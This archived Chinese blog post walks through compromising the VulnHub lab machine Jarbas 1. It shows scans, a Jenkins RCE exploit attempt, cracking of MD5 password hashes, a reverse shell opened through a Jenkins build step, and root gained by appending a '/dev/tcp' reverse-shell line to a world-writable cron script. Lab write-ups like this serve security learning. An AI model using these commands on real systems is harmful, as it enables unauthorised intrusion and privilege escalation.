---
title: Jarbas 1
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/19/jarbas-1
published_at: '2026-08-19'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 'Jarbas: 1 下载地址： https://download.vulnhub…'
license: 版权归原作者所有
content_hash: sha256:782d4398912e886797e8010ce6adb5d73ec4e2c14aa75921f19649ca6d9b844f
---

> **原文标题**：Jarbas 1
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/19/jarbas-1>
> **发布日期**：2026-08-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月19日2026年8月19日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# Jarbas: 1

下载地址：

https://download.vulnhub.com/jarbas/Jarbas.zip

## 信息收集

端口扫描：

```bash
sudo nmap --min-rate 10000 192.168.98.133
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 192.168.163.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-18 21:04 +0800
Nmap scan report for 192.168.163.133
Host is up (0.040s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 0.73 seconds
```

mysql数据库，ssh,代理。

指纹识别：

```bash
sudo nmap -sT -sC -sV -p22,80,3306,8080,99 192.168.163.133

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sC -sV -O -p22,80,3306,8080,99 192.168.163.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-18 21:12 +0800
Nmap scan report for 192.168.163.133
Host is up (0.0018s latency).

PORT     STATE  SERVICE  VERSION
22/tcp   open   ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 28:bc:49:3c:6c:43:29:57:3c:b8:85:9a:6d:3c:16:3f (RSA)
|   256 a0:1b:90:2c:da:79:eb:8f:3b:14:de:bb:3f:d2:e7:3f (ECDSA)
|_  256 57:72:08:54:b7:56:ff:c3:e6:16:6f:97:cf:ae:7f:76 (ED25519)
80/tcp   open   http     Apache httpd 2.4.6 ((CentOS) PHP/5.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) PHP/5.4.16
|_http-title: Jarbas - O Seu Mordomo Virtual!
| http-methods:
|_  Potentially risky methods: TRACE
99/tcp   closed metagram
3306/tcp open   mysql    MariaDB 10.3.23 or earlier (unauthorized)
8080/tcp open   http     Jetty 9.4.z-SNAPSHOT
|_http-title: Site doesn't have a title (text/html;charset=utf-8).
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Jetty(9.4.z-SNAPSHOT)
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14
Network Distance: 2 hops

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.83 seconds
```

系统CentOS，php5.4.16.

UDP扫描：

```bash
sudo nmap -sU --top-ports 100 192.168.163.133

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 192.168.163.133
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-18 21:34 +0800
Nmap scan report for 192.168.163.133
Host is up (0.0022s latency).
Not shown: 98 closed udp ports (port-unreach)
PORT     STATE         SERVICE
68/udp   open|filtered dhcpc
5353/udp open|filtered zeroconf

Nmap done: 1 IP address (1 host up) scanned in 98.27 seconds
```

Zeroconf：零配置网络技术

dhcp自动分配ip。

漏洞脚本扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --script=vuln -p22,80,8080,3306 192.168.163.133
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-18 21:36 +0800
Nmap scan report for 192.168.163.133
Host is up (0.0022s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
|_http-trace: TRACE is enabled
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=192.168.163.133
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://192.168.163.133:80/
|     Form id: wmtb
|     Form action: /web/submit
|
|     Path: http://192.168.163.133:80/
|     Form id:
|     Form action: /web/20020720170457/http://jarbas.com.br:80/user.php
|
|     Path: http://192.168.163.133:80/
|     Form id:
|_    Form action: /web/20020720170457/http://jarbas.com.br:80/busca/
|_http-sql-injection: ERROR: Script execution failed (use -d to debug)
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum:
|_  /icons/: Potentially interesting folder w/ directory listing
3306/tcp open  mysql
8080/tcp open  http-proxy
| http-enum:
|_  /robots.txt: Robots file

Nmap done: 1 IP address (1 host up) scanned in 62.13 seconds
```

可能存在跨站脚本请求，同时发现/icons目录：

后两个表单的 Action 路径极其可疑：

- `/web/20020720170457/http://jarbas.com.br:80/user.php`
- `/web/20020720170457/http://jarbas.com.br:80/busca/`

这种 URL 格式非常罕见。暗示这台服务器的 80 端口上运行着一个 **Web 代理脚本 (如 CGIProxy)**、**网页时光机 (Wayback Machine 类克隆)**，或者该网站存在一个用于请求外部 URL 的**重定向/代理功能**。Nmap 误把这些代理请求的路径当作了本地表单。这可能隐藏着 **SSRF (服务端请求伪造)** 漏洞。

80端口：

![image-20260818214719613](./images/02.webp)

大部分链接指向时光网站：

![image-20260818215016184](./images/03.webp)

8080端口：

![image-20260818215038945](./images/04.webp)

jenkins是一个著名web应用，那么就不用上目录扫描，直接有现成的路径文档。理论上可以搜索到CVE:

![image-20260818215252914](./images/05.webp)

2018年的是RCE漏洞：

[vulhub/jenkins/CVE-2018-1000861/README.zh-cn.md at master · vulhub/vulhub](https://github.com/vulhub/vulhub/blob/master/jenkins/CVE-2018-1000861/README.zh-cn.md)

文章当中的exp:

https://github.com/orangetw/awesome-jenkins-rce-2019.git

脚本是python2写的，小改一下就能兼容python3

```bash
curl -s -I http://192.168.163.133:8080/ | grep X-Jenkins
┌──(qingshu㉿localhost)-[~/awesome-jenkins-rce-2019]
└─$ curl -s -I http://192.168.163.133:8080/ | grep X-Jenkins
X-Jenkins: 2.113
X-Jenkins-Session: 8a37e295

python3 exp.py http://192.168.163.133:8080/ 'id'
┌──(qingshu㉿localhost)-[~/awesome-jenkins-rce-2019]
└─$ python3 proc.py http://192.168.163.133:8080/ "whoami"
[*] ANONYMOUS_READ disable!
[*] Bypass with CVE-2018-1000861!
[*] Exploit success!(it should be :P)
```

看看反弹shell：

这里打不进去。

对80端口进行目录爆破：

当然可以用Dirsearch

```bash
┌──(qingshu㉿localhost)-[~/awesome-jenkins-rce-2019]
└─$ sudo dirsearch -u http://192.168.163.133:80
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460

Output File: /home/qingshu/awesome-jenkins-rce-2019/reports/http_192.168.163.133_80/_26-08-18_22-31-52.txt

Target: http://192.168.163.133/

[22:31:52] Starting:
[22:31:54] 403 -  213B  - /.ht_wsr.txt
[22:31:54] 403 -  216B  - /.htaccess.bak1
[22:31:54] 403 -  216B  - /.htaccess.orig
[22:31:54] 403 -  218B  - /.htaccess.sample
[22:31:54] 403 -  216B  - /.htaccess.save
[22:31:54] 403 -  217B  - /.htaccess_extra
[22:31:54] 403 -  216B  - /.htaccess_orig
[22:31:54] 403 -  214B  - /.htaccessBAK
[22:31:54] 403 -  214B  - /.htaccess_sc
[22:31:54] 403 -  214B  - /.htaccessOLD
[22:31:54] 403 -  215B  - /.htaccessOLD2
[22:31:54] 403 -  207B  - /.html
[22:31:54] 403 -  206B  - /.htm
[22:31:54] 403 -  213B  - /.httr-oauth
[22:31:54] 403 -  212B  - /.htpasswds
[22:31:54] 403 -  216B  - /.htpasswd_test
[22:31:59] 200 -  359B  - /access.html
[22:32:10] 403 -  210B  - /cgi-bin/

Task Completed
```

/access.html

Gobuster:

![image-20260818224022626](./images/06.webp)

无果

加上-x拓展：

```bash
sudo gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,html,jsp,js -u 192.168.163.133:80 -t 64
```

![image-20260818224358861](./images/07.webp)

直接访问;

![image-20260818224633517](./images/08.webp)

```bash
tiago:5978a63b4654c73c60fa24f836386d87
trindade:f463f63616cb3f1e81ce46b39f882fd5
eder:9b38e2b1e8b12f426b0d208a7ab6cb98
```

使用hash-identifier识别hash类型：

```bash
──(qingshu㉿localhost)-[~/awesome-jenkins-rce-2019]
└─$ hash-identifier '5978a63b4654c73c60fa24f836386d87'
   #########################################################################
   #     __  __                     __           ______    _____           #
   #    /\ \/\ \                   /\ \         /\__  _\  /\  _ `\         #
   #    \ \ \_\ \     __      ____ \ \ \___     \/_/\ \/  \ \ \/\ \        #
   #     \ \  _  \  /'__`\   / ,__\ \ \  _ `\      \ \ \   \ \ \ \ \       #
   #      \ \ \ \ \/\ \_\ \_/\__, `\ \ \ \ \ \      \_\ \__ \ \ \_\ \      #
   #       \ \_\ \_\ \___ \_\/\____/  \ \_\ \_\     /\_____\ \ \____/      #
   #        \/_/\/_/\/__/\/_/\/___/    \/_/\/_/     \/_____/  \/___/  v1.2 #
   #                                                             By Zion3R #
   #                                                    www.Blackploit.com #
   #                                                   [email protected] #
   #########################################################################
--------------------------------------------------

Possible Hashs:
[+] MD5
[+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username)))

Least Possible Hashs:
[+] RAdmin v2.x
[+] NTLM
[+] MD4
[+] MD2
[+] MD5(HMAC)
[+] MD4(HMAC)
[+] MD2(HMAC)
[+] MD5(HMAC(Wordpress))
[+] Haval-128
[+] Haval-128(HMAC)
[+] RipeMD-128
[+] RipeMD-128(HMAC)
[+] SNEFRU-128
[+] SNEFRU-128(HMAC)
[+] Tiger-128
[+] Tiger-128(HMAC)
[+] md5($pass.$salt)
[+] md5($salt.$pass)
[+] md5($salt.$pass.$salt)
[+] md5($salt.$pass.$username)
[+] md5($salt.md5($pass))
[+] md5($salt.md5($pass))
[+] md5($salt.md5($pass.$salt))
[+] md5($salt.md5($pass.$salt))
[+] md5($salt.md5($salt.$pass))
[+] md5($salt.md5(md5($pass).$salt))
[+] md5($username.0.$pass)
[+] md5($username.LF.$pass)
[+] md5($username.md5($pass).$salt)
[+] md5(md5($pass))
[+] md5(md5($pass).$salt)
[+] md5(md5($pass).md5($salt))
[+] md5(md5($salt).$pass)
[+] md5(md5($salt).md5($pass))
[+] md5(md5($username.$pass).$salt)
[+] md5(md5(md5($pass)))
[+] md5(md5(md5(md5($pass))))
[+] md5(md5(md5(md5(md5($pass)))))
[+] md5(sha1($pass))
[+] md5(sha1(md5($pass)))
[+] md5(sha1(md5(sha1($pass))))
[+] md5(strtoupper(md5($pass)))
```

MD5的hash。

找在线网站寻找破解好的答案：

[Decrypt MD5, SHA1, MySQL, NTLM, SHA256, MD5 Email, SHA256 Email, SHA512, Wordpress, Bcrypt hashes for free online](https://hashes.com/en/decrypt/hash)

![image-20260818225506145](./images/09.webp)

填写验证码:

![image-20260818225554735](./images/10.webp)

```bash
5978a63b4654c73c60fa24f836386d87:italia99
9b38e2b1e8b12f426b0d208a7ab6cb98:vipsu
f463f63616cb3f1e81ce46b39f882fd5:marianna

tiago:italia99
trindade:vipsu
eder:marianna
```

尝试登录8080：

![image-20260819161845114](./images/11.webp)

只有这一组是可以登陆的。

创建流水线任务：

![image-20260819162416510](./images/12.webp)

在构建步骤选择执行bash命令选项：

![image-20260819162508350](./images/13.webp)

输入反弹shell语句，构建，得到shell：

![image-20260819162905264](./images/14.webp)

![image-20260819162925413](./images/15.webp)

```bash
┌──(qingshu㉿localhost)-[~]
└─$ nc -lvnp 9001
listening on [any] 9001 ...
connect to [172.21.182.66] from (UNKNOWN) [172.21.176.1] 53604
sh: no job control in this shell
sh-4.2$ pwd
pwd
/var/lib/jenkins/workspace/okk
sh-4.2$ whoami
whoami
jenkins
sh-4.2$
```

不知为何无法提升交互性，那就不管了,查看权限：

```bash
sudo -l

bash-4.2$ sudo -l
sudo -l

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

[sudo] password for jenkins: vipsu

Sorry, try again.
[sudo] password for jenkins: s

Sorry, try again.
[sudo] password for jenkins:

sudo: 3 incorre
```

查看不了。

查看自动任务：

```bash
bash-4.2$ file /etc/crontab
file /etc/crontab
/etc/crontab: ASCII text
bash-4.2$ cat /etc/crontab
cat /etc/crontab
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=root

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
*/5 * * * * root /etc/script/CleaningScript.sh >/dev/null 2>&1
bash-4.2$
```

以root用户每5分钟执行这个sh脚本文件，查看这个sh脚本文件文件：

```bash
cat /etc/script/CleaningScript.sh
#!/bin/bash

rm -rf /var/log/httpd/access_log.txt
```

删除访问日志。

查看这个文件的权限：

```bash
bash-4.2$ ls -la /etc/script/
ls -la /etc/script/
total 16
drwxr-xr-x.  2 root root   31 Apr  1  2018 .
drwxr-xr-x. 83 root root 8192 Aug 19 05:37 ..
-rwxrwxrwx.  1 root root   50 Apr  1  2018 CleaningScript.sh
bash-4.2$
```

可以写入可以运行，那就直接反弹shell拿到root：

```bash
└─$ nc -lvnp 9001
listening on [any] 9001 ...
connect to [172.21.182.66] from (UNKNOWN) [172.21.176.1] 49806
sh: no job control in this shell
sh-4.2$ echo "bash -i >& /dev/tcp/172.21.182.66/9002 0>&1" >> /etc/script/CleaningScript.sh
<ev/tcp/172.21.182.66/9002 0>&1" >> /etc/script/CleaningScript.sh
sh-4.2$ cat /etc/script/CleaningScript.sh
cat /etc/script/CleaningScript.sh
#!/bin/bash

rm -rf /var/log/httpd/access_log.txt
bash -i >& /dev/tcp/172.21.182.66/9002 0>&1
sh-4.2$
```

![image-20260819165509796](./images/16.webp)

成功拿到root.

```bash
[root@jarbas ~]# whoami
whoami
root
[root@jarbas ~]# pwd
pwd
/root
[root@jarbas ~]# hostname
hostname
jarbas
[root@jarbas ~]#
```

```bash
ls -la
total 36
dr-xr-x---.  3 root root  156 Apr  2  2018 .
dr-xr-xr-x. 17 root root  224 Mar 31  2018 ..
-rw-------.  1 root root 2824 Apr  2  2018 .bash_history
-rw-r--r--.  1 root root   18 Dec 29  2013 .bash_logout
-rw-r--r--.  1 root root  176 Dec 29  2013 .bash_profile
-rw-r--r--.  1 root root  176 Dec 29  2013 .bashrc
-rw-r--r--.  1 root root  100 Dec 29  2013 .cshrc
-rw-r--r--.  1 root root  156 Apr  2  2018 flag.txt
drwxr-----.  3 root root   19 Apr  1  2018 .pki
-rw-r--r--.  1 root root  129 Dec 29  2013 .tcshrc
-rw-------.  1 root root 5233 Apr  2  2018 .viminfo
[root@jarbas ~]# cat flag.txt
cat flag.txt
Hey!

Congratulations! You got it! I always knew you could do it!
This challenge was very easy, huh? =)

Thanks for appreciating this machine.

@tiagotvrs
```

[Jarbas 1](https://grrchmy.cn/2026/08/19/jarbas-1/)
<https://grrchmy.cn/2026/08/19/jarbas-1/>

作者
:   清屿

发布于
:   2026年8月19日

更新于
:   2026年8月19日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
